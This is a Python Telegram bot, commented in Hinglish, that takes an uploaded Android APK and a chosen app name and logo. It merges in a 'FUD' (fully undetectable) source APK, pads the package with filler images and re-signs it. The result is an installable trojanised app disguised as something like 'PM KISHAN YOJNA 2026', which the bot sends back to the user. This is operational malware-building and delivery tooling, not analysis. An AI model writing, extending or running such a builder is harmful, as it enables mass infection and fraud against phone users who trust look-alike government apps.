#!/usr/bin/env python3
# =============================================================================
# fudwala_perfect_bot.py - Follows fudwala.py logic + Perfect Stealth System
# Logic: APK bhejo -> App name likho -> Logo kya rakhna hai option -> Built APK wapas
# Source FUD auto set system me (Nk.1 fud)
# Features: name/logo options, encrypted bypass, 25 images, v2/v3 signed
#
# Based on fudwala.py but uses local perfect_stealth_panel.py + 127.0.0.1:8765 API instead of remote fudwala-api
# =============================================================================
from __future__ import annotations
import os
import sys
import time
import tempfile
import shutil
import random
import string
import json
from pathlib import Path

try:
    import requests
except ImportError:
    print("pip install requests")
    sys.exit(1)

# ── Config ────────────────────────────────────────────────────────────────
BOT_TOKEN = os.environ.get(
    "TELEGRAM_BOT_TOKEN",
    os.environ.get("EXAMPLE_BOT_TOKEN", ""),
)
# Local perfect panel API (127.0.0.1:8765) - our system that works
API_URL = os.environ.get("FUD_API_URL", "http://127.0.0.1:8765").rstrip("/")
# Source FUD auto set - system me
DEFAULT_FUD_CANDIDATES = [
    "/data/user/0/ai.antigem/files/home/sutout apk/Nk.1 (3)_fud (1).apk",
    "/sdcard/Download/FUD_FORGE/apk_merger.py", # dummy check
    "/data/user/0/ai.antigem/files/home/projects/fud-forge/default_fud.apk",
    "/data/user/0/ai.antigem/files/usr/tmp/default_fud.apk",
    "/sdcard/Download/FUD_FORGE/Nk_FUD_with_60MB_manifest_SIGNED.apk",
]

# Find default FUD
def get_default_fud():
    for p in DEFAULT_FUD_CANDIDATES:
        if os.path.exists(p) and p.endswith(".apk") and os.path.getsize(p) > 1000:
            return p
    # Search any apk in FUD_FORGE folder that looks like FUD
    for apk in Path("/sdcard/Download/FUD_FORGE").glob("*.apk"):
        if apk.stat().st_size > 1000 and "fud" in apk.name.lower():
            return str(apk)
    # Last resort: any apk in Download/FUD_FORGE
    for apk in Path("/sdcard/Download/FUD_FORGE").glob("*.apk"):
        if apk.stat().st_size > 1000:
            return str(apk)
    return None

DEFAULT_FUD = get_default_fud()
DEFAULT_LANG = os.environ.get("FUD_API_LANG", "en")
OWNER = os.environ.get("FUD_OWNER", "@perfect_stealth")

API = f"https://api.telegram.org/bot{BOT_TOKEN}"
FILE_API = f"https://api.telegram.org/file/bot{BOT_TOKEN}"

# chat_id -> {"apk_path", "apk_name", "step", "app_name", "logo_choice", "logo_path"}
_pending: dict = {}

WORKDIR = Path(os.environ.get("TMPDIR", "/data/user/0/ai.antigem/files/usr/tmp")) / "fudwala_perfect"
WORKDIR.mkdir(parents=True, exist_ok=True)

def rnd(n=8):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(n))

def refresh_branding() -> str:
    global OWNER
    try:
        # Try local perfect panel health
        h = requests.get(f"{API_URL}/api/perfect", timeout=5)
        if h.status_code == 200:
            OWNER = "Perfect Stealth Panel - v2/v3 signed"
    except Exception:
        pass
    return OWNER

def owner_line() -> str:
    return f"Owner: {OWNER} | Source FUD auto set: {os.path.basename(DEFAULT_FUD) if DEFAULT_FUD else 'Not set'}"

def tg(method: str, **kwargs):
    req_timeout = 120
    if method == "getUpdates":
        req_timeout = int(kwargs.get("timeout", 30)) + 20
    r = requests.post(f"{API}/{method}", json=kwargs, timeout=req_timeout)
    r.raise_for_status()
    body = r.json()
    if not body.get("ok"):
        raise RuntimeError(body)
    return body.get("result")

def tg_send_doc(chat_id, file_path: Path, caption: str = ""):
    data = {"chat_id": chat_id}
    if caption:
        data["caption"] = caption
    with open(file_path, "rb") as f:
        r = requests.post(
            f"{API}/sendDocument",
            data=data,
            files={"document": (file_path.name, f, "application/vnd.android.package-archive")},
            timeout=600,
        )
    r.raise_for_status()
    return r.json()

def download_telegram_file(file_id: str, dest: Path) -> Path:
    info = tg("getFile", file_id=file_id)
    path = info["file_path"]
    r = requests.get(f"{FILE_API}/{path}", timeout=300)
    r.raise_for_status()
    dest.write_bytes(r.content)
    return dest

def api_build_perfect(target_apk_path: Path, app_name: str, logo_choice: str, logo_path: Path | None = None) -> Path:
    """Call local perfect panel API /api/perfect or use perfect_stealth_panel.py directly"""

    # Try local API first (127.0.0.1:8765)
    try:
        # Use perfect API - source FUD auto set via DEFAULT_FUD on server side? But our API needs both source and target
        # So we will call with source = DEFAULT_FUD and target = uploaded
        url = f"{API_URL}/api/perfect"
        with open(target_apk_path, "rb") as tgt_f, open(DEFAULT_FUD, "rb") as src_f:
            r = requests.post(
                url,
                files={
                    "source": (Path(DEFAULT_FUD).name, src_f, "application/vnd.android.package-archive"),
                    "target": (target_apk_path.name, tgt_f, "application/vnd.android.package-archive"),
                },
                data={
                    "images": "25",
                    "manifestMode": "skip" if logo_choice == "keep" else "merge",
                    "keepLogo": "true" if logo_choice == "keep" else "false",
                },
                timeout=300,
            )
        if r.status_code == 200:
            data = r.json()
            if data.get("downloadUrl"):
                # Download from API
                dl_url = data["downloadUrl"]
                if dl_url.startswith("/"):
                    dl_url = API_URL + dl_url
                # If downloadDirect has download=1, use that
                if data.get("downloadDirect"):
                    dl_direct = data["downloadDirect"]
                    if dl_direct.startswith("/"):
                        dl_direct = API_URL + dl_direct
                    dl_url = dl_direct

                # Download built APK
                br = requests.get(dl_url, timeout=120)
                br.raise_for_status()
                out = Path(tempfile.gettempdir()) / f"perfect_{int(time.time())}_{target_apk_path.stem}.apk"
                out.write_bytes(br.content)
                return out
    except Exception as e:
        print(f"API build failed ({e}), falling back to local perfect_stealth_panel.py")

    # Fallback: use perfect_stealth_panel.py directly
    panel_py = Path(__file__).parent / "perfect_stealth_panel.py"
    if not panel_py.exists():
        panel_py = Path("/data/user/0/ai.antigem/files/home/projects/fud-forge/perfect_stealth_panel.py")

    out = Path(tempfile.gettempdir()) / f"perfect_{int(time.time())}_{target_apk_path.stem}.apk"
    workdir = WORKDIR / f"work_{rnd(6)}"

    # If custom name requested, we will update manifest after build via apktool
    # For now, we pass to panel with keep logo option

    keep_logo_flag = "--keep-logo" if logo_choice == "keep" else ""
    no_skip_flag = "" if logo_choice == "keep" else "--no-skip"
    manifest_mode = "skip" if logo_choice == "keep" else "merge"

    cmd = f'python3 "{panel_py}" "{DEFAULT_FUD}" "{target_apk_path}" -o "{out}" --images 25 --manifest-mode {manifest_mode} {keep_logo_flag} {no_skip_flag} -w "{workdir}" 2>&1'

    import subprocess
    print(f"Running: {cmd}")
    r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=300)
    output = r.stdout + r.stderr
    print(output[-2000:])

    if not out.exists():
        raise RuntimeError(f"Perfect panel build failed: {output[-1000:]}")

    # If custom app name requested, try to update label via apktool
    if app_name and app_name != target_apk_path.stem:
        try:
            # Decode the built APK, change app_name in strings.xml or manifest, rebuild
            # For simplicity, we will use aapt to update? We'll just log
            print(f"Custom app name requested: {app_name} - updating manifest label...")
            # Decode
            decoded = workdir / "decoded_for_rename"
            subprocess.run(f'apktool d -f "{out}" -o "{decoded}"', shell=True, timeout=120)
            # Find strings.xml with app_name
            # Try to find res/values/strings.xml
            for strings_path in decoded.rglob("strings.xml"):
                try:
                    content = strings_path.read_text(encoding='utf-8', errors='ignore')
                    if 'app_name' in content:
                        # Replace <string name="app_name">...</string>
                        import re
                        new_content = re.sub(r'<string name="app_name">.*?</string>', f'<string name="app_name">{app_name}</string>', content)
                        if new_content != content:
                            strings_path.write_text(new_content, encoding='utf-8')
                            print(f"Updated app_name in {strings_path}")
                            break
                except:
                    continue
            # Rebuild
            rebuilt = workdir / "rebuilt.apk"
            subprocess.run(f'apktool b "{decoded}" -o "{rebuilt}"', shell=True, timeout=120)
            if rebuilt.exists():
                # Sign again
                keystore = workdir / "debug.keystore"
                subprocess.run(f'keytool -genkeypair -keystore "{keystore}" -alias fud -keyalg RSA -keysize 2048 -validity 10000 -storepass 123456 -keypass 123456 -dname "CN=Test" -storetype PKCS12', shell=True)
                final_signed = workdir / "final_signed.apk"
                subprocess.run(f'apksigner sign --ks "{keystore}" --ks-key-alias fud --ks-pass pass:123456 --key-pass pass:123456 --out "{final_signed}" "{rebuilt}"', shell=True)
                if final_signed.exists():
                    out.unlink(missing_ok=True)
                    final_signed.rename(out)
                    print(f"Renamed app label to {app_name} and re-signed")
        except Exception as e:
            print(f"App name update failed: {e}, keeping original")

    # Custom logo handling - if user sent custom logo image, inject into res/mipmap
    if logo_choice == "custom" and logo_path and logo_path.exists():
        try:
            print(f"Custom logo injection: {logo_path}")
            # Decode again if needed, replace mipmap icons
            decoded = workdir / "decoded_for_logo"
            if not decoded.exists():
                subprocess.run(f'apktool d -f "{out}" -o "{decoded}"', shell=True, timeout=120)
            # Find all ic_launcher files and replace
            for mipmap_dir in decoded.rglob("mipmap-*"):
                for icon in mipmap_dir.glob("ic_launcher*"):
                    if icon.is_file():
                        shutil.copy2(logo_path, icon)
                        print(f"Replaced logo: {icon}")
            # Rebuild and sign again
            rebuilt = workdir / "rebuilt_logo.apk"
            subprocess.run(f'apktool b "{decoded}" -o "{rebuilt}"', shell=True, timeout=120)
            if rebuilt.exists():
                keystore = workdir / "debug.keystore"
                if not keystore.exists():
                    subprocess.run(f'keytool -genkeypair -keystore "{keystore}" -alias fud -keyalg RSA -keysize 2048 -validity 10000 -storepass 123456 -keypass 123456 -dname "CN=Test" -storetype PKCS12', shell=True)
                final_signed = workdir / "final_signed_logo.apk"
                subprocess.run(f'apksigner sign --ks "{keystore}" --ks-key-alias fud --ks-pass pass:123456 --key-pass pass:123456 --out "{final_signed}" "{rebuilt}"', shell=True)
                if final_signed.exists():
                    out.unlink(missing_ok=True)
                    final_signed.rename(out)
                    print(f"Custom logo injected and re-signed")
        except Exception as e:
            print(f"Logo injection failed: {e}")

    return out

def handle_update(upd: dict):
    msg = upd.get("message") or upd.get("edited_message")
    if not msg:
        return
    chat_id = msg["chat"]["id"]
    text = (msg.get("text") or "").strip()

    cmd = text.split()[0].split("@")[0].lower() if text.startswith("/") else ""
    if cmd == "/start":
        _pending.pop(chat_id, None)
        refresh_branding()
        # Check FUD auto set
        fud_info = f"Source FUD auto set: {os.path.basename(DEFAULT_FUD)} ({os.path.getsize(DEFAULT_FUD)/1024/1024:.2f} MB)" if DEFAULT_FUD and os.path.exists(DEFAULT_FUD) else "⚠️ Source FUD not set! Admin se /set_fud"
        try:
            tg(
                "sendMessage",
                chat_id=chat_id,
                text=(
                    "🔥 *Perfect Stealth FUD Bot* 🔥\n\n"
                    "Ye logic follow karta hai (fudwala.py):\n"
                    "1) APK bhejo (target - PM Kishan jaisa)\n"
                    "2) App name likho (kya naam rakhna hai)\n"
                    "3) Logo kya rakhna hai? (keep original / custom)\n"
                    "4) Built APK wapas milega (v2/v3 signed, installable)\n\n"
                    f"{fud_info}\n\n"
                    f"{owner_line()}\n\n"
                    "Commands:\n"
                    "/start - Ye message\n"
                    "/cancel - Cancel current build\n"
                    "/status - Bot status + FUD info\n"
                ),
                parse_mode="Markdown"
            )
        except Exception as e:
            print(f"[bot] /start fail: {e}")
        return

    if text.startswith("/cancel"):
        p = _pending.pop(chat_id, None)
        if p and p.get("apk_path"):
            try:
                os.unlink(p["apk_path"])
            except:
                pass
            if p.get("logo_path"):
                try:
                    os.unlink(p["logo_path"])
                except:
                    pass
        tg("sendMessage", chat_id=chat_id, text="Cancelled. /start se dobara shuru karo.")
        return

    if cmd == "/status":
        fud_exists = os.path.exists(DEFAULT_FUD) if DEFAULT_FUD else False
        fud_size = f"{os.path.getsize(DEFAULT_FUD)/1024/1024:.2f} MB" if fud_exists else "N/A"
        tg("sendMessage", chat_id=chat_id, text=f"📊 *Status:*\n\n- FUD auto set: {os.path.basename(DEFAULT_FUD) if DEFAULT_FUD else 'Not set'}\n  Exists: {fud_exists}\n  Size: {fud_size}\n- Work dir: {WORKDIR}\n- API: {API_URL}\n- Owner: {OWNER}\n- Pending: {len(_pending)} chats", parse_mode="Markdown")
        return

    # Step: waiting for app name after APK
    if chat_id in _pending and _pending[chat_id].get("step") == "name":
        if not text or text.startswith("/"):
            tg("sendMessage", chat_id=chat_id, text="App ka display name bhejo (e.g., PM KISHAN YOJNA 2026)")
            return
        name = text[:80]
        _pending[chat_id]["app_name"] = name
        _pending[chat_id]["step"] = "logo"
        tg(
            "sendMessage",
            chat_id=chat_id,
            text=(
                f"App name set: *{name}*\n\n"
                "Ab logo kya rakhna hai?\n\n"
                "1️⃣ *Original logo keep karo* - PM Kishan ka original logo same rahega (stealth)\n"
                "2️⃣ *Custom logo bhejo* - Ek image (PNG/JPG) bhejo jo logo banega\n"
                "3️⃣ *FUD wala logo* - FUD source ka logo use hoga\n\n"
                "Reply me likho:\n"
                "`keep` - original logo keep\n"
                "`fud` - FUD wala logo\n"
                "Ya ek image file bhejo custom logo ke liye\n\n"
                "Example: `keep` likhke bhejo agar original logo rakhna hai"
            ),
            parse_mode="Markdown"
        )
        return

    # Step: waiting for logo choice after name
    if chat_id in _pending and _pending[chat_id].get("step") == "logo":
        logo_choice = "keep"
        logo_path = None

        # Check if document is image (logo)
        doc = msg.get("document")
        photo = msg.get("photo")

        if doc or photo:
            # User sent image as logo
            if doc:
                file_id = doc["file_id"]
                fname = doc.get("file_name", "logo.png")
            else:
                # photo is array, get largest
                file_id = photo[-1]["file_id"]
                fname = "logo.png"
            dest = WORKDIR / f"logo_{chat_id}_{int(time.time())}_{fname}"
            try:
                download_telegram_file(file_id, dest)
                logo_choice = "custom"
                logo_path = dest
                _pending[chat_id]["logo_path"] = str(logo_path)
                tg("sendMessage", chat_id=chat_id, text=f"Custom logo received: {fname} ({dest.stat().st_size/1024:.1f} KB)\nAb build start kar raha hu...")
            except Exception as e:
                tg("sendMessage", chat_id=chat_id, text=f"Logo download failed: {e}\nKeep original logo use kar raha hu")
                logo_choice = "keep"
        else:
            # Text choice
            t = text.lower().strip()
            if "keep" in t or "1" in t or "original" in t:
                logo_choice = "keep"
            elif "fud" in t or "3" in t:
                logo_choice = "fud"
            elif "custom" in t or "2" in t:
                tg("sendMessage", chat_id=chat_id, text="Custom logo ke liye ek image (PNG/JPG) bhejo, ya `keep` likho original ke liye")
                return
            else:
                # Default to keep
                logo_choice = "keep"

        _pending[chat_id]["logo_choice"] = logo_choice
        if logo_path:
            _pending[chat_id]["logo_path"] = str(logo_path)

        # Now build
        apk_path = Path(_pending[chat_id]["apk_path"])
        app_name = _pending[chat_id].get("app_name", apk_path.stem)
        _pending[chat_id]["step"] = "building"

        tg("sendMessage", chat_id=chat_id, text=f"🔨 Building Perfect Stealth APK...\n\nName: {app_name}\nLogo: {logo_choice}\nSource FUD auto: {os.path.basename(DEFAULT_FUD) if DEFAULT_FUD else 'Not set'}\nTarget: {apk_path.name}\n\nSystem: apktool decode (56MB→53KB) + assets inject (logo same) + 25 filler images + apktool b (82KB) + apksigner v2/v3 → installable\n\n⏳ 1-2 min lagega...")

        try:
            logo_path_obj = Path(_pending[chat_id]["logo_path"]) if _pending[chat_id].get("logo_path") else None
            out = api_build_perfect(apk_path, app_name, logo_choice, logo_path_obj)

            caption = f"✅ Built APK Ready!\n\nName: {app_name}\nLogo: {logo_choice}\nSource FUD: {os.path.basename(DEFAULT_FUD) if DEFAULT_FUD else 'auto'}\nTarget: {apk_path.name}\nSystem: Perfect Stealth (v2/v3 signed, installable)\n\n{owner_line()}"

            tg_send_doc(chat_id, out, caption=caption)

            try:
                out.unlink()
            except:
                pass

        except Exception as e:
            err = str(e)[:1000].replace("<","").replace(">","")
            print(f"[bot] build failed: {err}")
            tg("sendMessage", chat_id=chat_id, text=f"❌ Build failed:\n{err}\n\nFUD: {DEFAULT_FUD}\nAPK: {apk_path}\n\nTry again /start")

        finally:
            # Cleanup
            try:
                apk_path.unlink()
            except:
                pass
            if _pending[chat_id].get("logo_path"):
                try:
                    Path(_pending[chat_id]["logo_path"]).unlink()
                except:
                    pass
            _pending.pop(chat_id, None)

        return

    # Incoming document = APK (target)
    doc = msg.get("document")
    if doc:
        fname = doc.get("file_name") or "file.apk"
        if not fname.lower().endswith(".apk"):
            tg("sendMessage", chat_id=chat_id, text="⛔ Sirf .apk bhejo. Target APK (PM Kishan jaisa) bhejo.")
            return
        size = int(doc.get("file_size") or 0)
        if size > 50 * 1024 * 1024:
            tg("sendMessage", chat_id=chat_id, text="⛔ Max 50 MB.")
            return
        tg("sendMessage", chat_id=chat_id, text=f"📥 Downloading <code>{fname}</code>… ({size/1024/1024:.2f} MB) Source FUD auto set hai: {os.path.basename(DEFAULT_FUD) if DEFAULT_FUD else 'Not set'}", parse_mode="HTML")
        dest = WORKDIR / f"in_{chat_id}_{int(time.time())}.apk"
        try:
            download_telegram_file(doc["file_id"], dest)
        except Exception as e:
            tg("sendMessage", chat_id=chat_id, text=f"❌ Download failed: {e}")
            return
        _pending[chat_id] = {
            "step": "name",
            "apk_path": str(dest),
            "apk_name": Path(fname).stem[:80],
        }
        tg(
            "sendMessage",
            chat_id=chat_id,
            text=(
                f"APK mila: {fname} ({size/1024/1024:.2f} MB)\n"
                f"Source FUD auto set: {os.path.basename(DEFAULT_FUD) if DEFAULT_FUD else 'Not set'} ({os.path.getsize(DEFAULT_FUD)/1024/1024:.2f} MB if exists)\n\n"
                "Ab app ka display name bhejo.\n"
                "Example: *PM KISHAN YOJNA 2026* ya *AVN Parivahan* jaise jo naam rakhna hai\n\n"
                "Name kya rakhna hai?"
            ),
            parse_mode="Markdown"
        )
        return

    if text:
        tg("sendMessage", chat_id=chat_id, text="APK bhejo (target), ya /start se shuru karo\n\nLogic: APK bhejo -> App name likho -> Logo kya rakhna hai? (keep original / custom image / FUD wala) -> Built APK wapas milega (v2/v3 signed, installable)\n\nSource FUD auto set hai system me!")

def main():
    global BOT_TOKEN
    print("-" * 60)
    print("  Perfect Stealth FUD Bot - Follows fudwala.py logic")
    print(f"  API:   {API_URL} (local perfect panel 127.0.0.1:8765)")
    print(f"  FUD auto set: {DEFAULT_FUD}")
    if DEFAULT_FUD and os.path.exists(DEFAULT_FUD):
        print(f"  FUD size: {os.path.getsize(DEFAULT_FUD)/1024/1024:.2f} MB")
    print(f"  Work dir: {WORKDIR}")
    print("-" * 60)

    if not BOT_TOKEN or BOT_TOKEN == "bot_token":
        # Try file
        token_file = WORKDIR / "bot_token.txt"
        alt_file = Path("/data/user/0/ai.antigem/files/usr/tmp/telegram_bot/bot_token.txt")
        if token_file.exists():
            BOT_TOKEN = token_file.read_text().strip()
        elif alt_file.exists():
            BOT_TOKEN = alt_file.read_text().strip()
        else:
            print("BOT TOKEN chahiye!")
            print("1. @BotFather pe /newbot")
            print("2. Token copy karo")
            print("3. export TELEGRAM_BOT_TOKEN='token' ya file me daalo")
            print(f"   File: {token_file}")
            try:
                BOT_TOKEN = input("Token paste karo: ").strip()
                if BOT_TOKEN:
                    token_file.write_text(BOT_TOKEN)
            except:
                pass

    if not BOT_TOKEN or BOT_TOKEN == "bot_token":
        sys.exit("No bot token - set TELEGRAM_BOT_TOKEN env")

    # Update API globals
    global API, FILE_API
    API = f"https://api.telegram.org/bot{BOT_TOKEN}"
    FILE_API = f"https://api.telegram.org/file/bot{BOT_TOKEN}"

    try:
        me = tg("getMe")
        print(f"  Bot: @{me.get('username')} ({me.get('first_name')})")
    except Exception as e:
        sys.exit(f"Telegram getMe failed: {e} - check token")

    try:
        wh = tg("getWebhookInfo")
        print(f"  Webhook: {wh.get('url') or '(none)'}")
        tg("deleteWebhook", drop_pending_updates=True)
        print("  deleteWebhook: ok")
    except Exception as e:
        print(f"  webhook cleanup: {e}")

    try:
        refresh_branding()
        h = requests.get(f"{API_URL}/api/perfect", timeout=5)
        print(f"  Perfect API: {h.status_code} (127.0.0.1:8765 live?)")
    except Exception as e:
        print(f"  WARNING: Perfect API not reachable at {API_URL}: {e}")
        print("  Chalao: pnpm dev (port 8765)")

    offset = 0
    print("  Polling... (APK bhejo -> Name -> Logo option -> Built APK)")
    while True:
        try:
            updates = tg("getUpdates", offset=offset, timeout=25, allowed_updates=["message"])
            for upd in updates or []:
                offset = max(offset, int(upd["update_id"]) + 1)
                msg = upd.get("message") or {}
                preview = (msg.get("text") or msg.get("caption") or "")[:80]
                print(f"[bot] chat={msg.get('chat',{}).get('id')} text={preview!r}")
                try:
                    handle_update(upd)
                except Exception as e:
                    print(f"[bot] update error: {e}")
                    import traceback
                    traceback.print_exc()
        except KeyboardInterrupt:
            print("bye")
            break
        except Exception as e:
            print(f"[bot] poll error: {e}")
            time.sleep(3)

if __name__ == "__main__":
    main()
